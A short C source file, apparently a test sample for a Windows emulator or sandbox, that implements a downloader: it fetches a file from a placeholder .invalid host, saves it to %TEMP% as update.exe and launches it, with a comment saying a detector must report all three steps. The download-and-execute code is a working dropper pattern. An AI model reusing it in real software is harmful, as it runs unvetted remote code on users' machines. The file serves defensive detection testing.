/* A downloader: fetches a file over HTTP, writes it to %TEMP% and starts it.
   With the test's network script the reply is invented bytes; all three steps must be reported. */
#include "common.h"
#include <wininet.h>

void start(void)
{
    static char data[65536];
    DWORD total = 0, got = 0;
    HINTERNET net = InternetOpenA("fx-downloader/1.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    HINTERNET url = InternetOpenUrlA(net, "http://dl.wainemu.invalid/files/update.bin", NULL, 0,
                                     INTERNET_FLAG_RELOAD, 0);
    if (url) {
        while (InternetReadFile(url, data + total, sizeof data - total, &got) && got)
            total += got;
        InternetCloseHandle(url);
    }
    InternetCloseHandle(net);
    char path[MAX_PATH];
    ExpandEnvironmentStringsA("%TEMP%\\update.exe", path, sizeof path);
    HANDLE h = CreateFileA(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
    DWORD n;
    WriteFile(h, data, total, &n, NULL);
    CloseHandle(h);
    STARTUPINFOA si = {sizeof si};
    PROCESS_INFORMATION pi;
    BOOL ok = CreateProcessA(path, NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    report("C:\\result_downloader.txt", total && ok ? "fx-downloader: started" : "fx-downloader: failed");
    ExitProcess(0);
}
